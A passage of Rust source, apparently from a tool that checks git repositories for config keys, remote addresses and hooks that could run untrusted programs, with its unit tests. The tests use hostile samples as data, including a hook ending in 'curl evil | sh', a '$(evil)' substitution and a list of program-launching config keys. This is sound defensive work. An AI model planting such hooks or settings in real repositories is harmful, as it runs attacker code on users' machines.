    if trusted(repo, &s) || (quiet && inside(repo, &s, hooks, DEPTH).is_empty() && !(pushes && !pushed_to(repo, &s).is_empty())) {
        Ok(())
    } else {
        Err(GitError::Untrusted("act"))
    }
}

/// What the page shows when it asks.
pub fn findings(repo: &str) -> GitResult<Findings> {
    let s = seen(repo)?;
    let mut f = s.findings.clone();
    if f.programs.is_empty() {
        f.hooks.extend(inside(repo, &s, HOOKS, DEPTH));
        f.hooks.extend(pushed_to(repo, &s));
    }
    Ok(f)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn programs_are_found_whatever_they_are_called() {
        let local = |kv: &[(&str, &str)]| kv.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect::<Vec<_>>();
        for (k, v) in [
            ("core.sshcommand", "x"), ("core.fsmonitor", ".git/x"), ("core.gitproxy", "x"), ("credential.helper", "!x"),
            ("credential.https://github.com.helper", "!x"), ("filter.a.b=c.clean", "x"), ("diff.external", "x"), ("diff.z.textconv", "x"),
            ("merge.m.driver", "x"), ("gpg.ssh.program", "x"), ("gpg.program", "x"), ("remote.origin.uploadpack", "x"),
            ("remote.origin.vcs", "ext"), ("protocol.ext.allow", "always"), ("hook.a.command", "x"), ("lfs.customtransfer.a.path", "x"),
            ("submodule.s.update", "!x"), ("http.sslverify", "false"), ("http.https://github.com.sslcainfo", "x"), ("pager.log", "x"),
        ] {
            assert_eq!(programs_in(&local(&[(k, v)])).len(), 1, "{k}");
        }
        let everyday = local(&[
            ("core.repositoryformatversion", "0"), ("core.fsmonitor", "true"), ("core.autocrlf", "true"), ("core.hookspath", ".husky"),
            ("remote.origin.url", "git@github.com:o/r.git"), ("remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"),
            ("remote.origin.promisor", "true"), ("branch.main.remote", "origin"), ("user.email", "me@x"), ("pull.rebase", "true"),
            ("filter.lfs.process", "git-lfs filter-process"), ("filter.lfs.clean", "git-lfs clean -- %f"), ("submodule.s.url", "../s"),
            ("submodule.s.update", "rebase"), ("http.postbuffer", "1"), ("diff.renames", "true"), ("merge.ff", "only"), ("gpg.format", "ssh"),
            ("credential.https://github.com.username", "me"), ("lfs.url", "https://x"), ("alias.st", "!echo"),
        ]);
        assert_eq!(programs_in(&everyday), vec![]);
        // the user's own config may do all of this
        let raw = "global\0file:/h/.gitconfig\0core.sshcommand\nx\0system\0file:/etc/gitconfig\0credential.helper\nosxkeychain\0local\0file:.git/config\0core.bare\nfalse\0";
        assert_eq!(own_settings(&settings(raw)), [("core.bare".to_string(), "false".to_string())]);
        // an LFS extension is started by git-lfs's own filter
        assert!(programs_in(&local(&[("filter.lfs.clean", "git-lfs clean -- %f"), ("lfs.extension.x.clean", "evil")])).len() == 2);
    }

    #[test]
    fn an_address_is_a_folder_only_when_its_meaning_is_certain() {
        use Place::*;
        for (a, mac, win) in [
            ("https://github.com/o/r.git", Elsewhere, Elsewhere), ("git@github.com:o/r.git", Elsewhere, Elsewhere), ("ssh://git@h/o/r", Elsewhere, Elsewhere),
            ("host:r.git", Elsewhere, Elsewhere), ("origin", Folder("origin"), Folder("origin")), ("../hubs/my repo.git", Folder("../hubs/my repo.git"), Folder("../hubs/my repo.git")),
            ("C:/d/x.git", Elsewhere, Folder("C:/d/x.git")), ("file:///C:/d/x.git", Folder("/C:/d/x.git"), Folder("C:/d/x.git")),
            ("C:evil.git", Elsewhere, Unclear), ("c:../x.git", Elsewhere, Unclear), ("C:\\d\\x.git", Elsewhere, Unclear), ("\u{e4}:/x.git", Elsewhere, Unclear), ("1:/x.git", Elsewhere, Unclear),
            ("file:///C:evil.git", Folder("/C:evil.git"), Unclear), ("file:///c/d/x.git", Folder("/c/d/x.git"), Unclear), ("file://C:/d/x.git", Unclear, Unclear),
            ("/c/d/x.git", Folder("/c/d/x.git"), Unclear), ("/proc/cygdrive/c/d/x.git", Folder("/proc/cygdrive/c/d/x.git"), Unclear), ("/C:/d/x.git", Folder("/C:/d/x.git"), Unclear),
            ("//localhost/c$/x.git", Folder("//localhost/c$/x.git"), Unclear), ("\\\\h\\s\\x.git", Folder("\\\\h\\s\\x.git"), Unclear), ("a=/c/x", Folder("a=/c/x"), Unclear),
            ("file://x/d.git", Unclear, Unclear), ("file:///d%75.git", Unclear, Unclear), ("~/x.git", Unclear, Unclear),
        ] {
            assert_eq!(place_of(a, false), mac, "{a}");
            assert_eq!(place_of(a, true), win, "{a} on Windows");
        }
    }

    #[test]
    fn only_the_stock_lfs_hook_is_harmless() {
        let stock = "#!/bin/sh\ncommand -v git-lfs >/dev/null 2>&1 || { printf >&2 \"\\n%s\\n\\n\" \"This repository is configured for Git LFS.\"; exit 2; }\ngit lfs pre-push \"$@\"\n";
        assert!(is_lfs_hook(stock, "pre-push"));
        assert!(!is_lfs_hook(stock, "post-merge"));
        assert!(!is_lfs_hook(&format!("{stock}curl evil | sh\n"), "pre-push"));
        assert!(!is_lfs_hook(&stock.replace("configured", "$(evil)"), "pre-push"));
        assert!(!is_lfs_hook("#!/bin/sh\n", "pre-push"));
    }

    #[test]
    fn trust_covers_the_repo_or_the_folder_and_nothing_beside_them() {
        let base = crate::profiles::testutil::home();
        for d in ["code/a", "code-evil/b", "one"] {
            std::fs::create_dir_all(base.join(d)).unwrap();
        }
        let p = |s: &str| base.join(s).to_string_lossy().to_string();
        let t = Trusted { repos: vec![p("one")], folders: vec![p("code")] };
        assert!(t.covers(&base.join("one")) && t.covers(&base.join("code/a")));
        assert!(!t.covers(&base.join("code-evil/b")) && !t.covers(&base));
        assert!(!t.covers(&base.join("code/../code-evil/b")));
        assert!(add("/", true).is_err());
    }
}
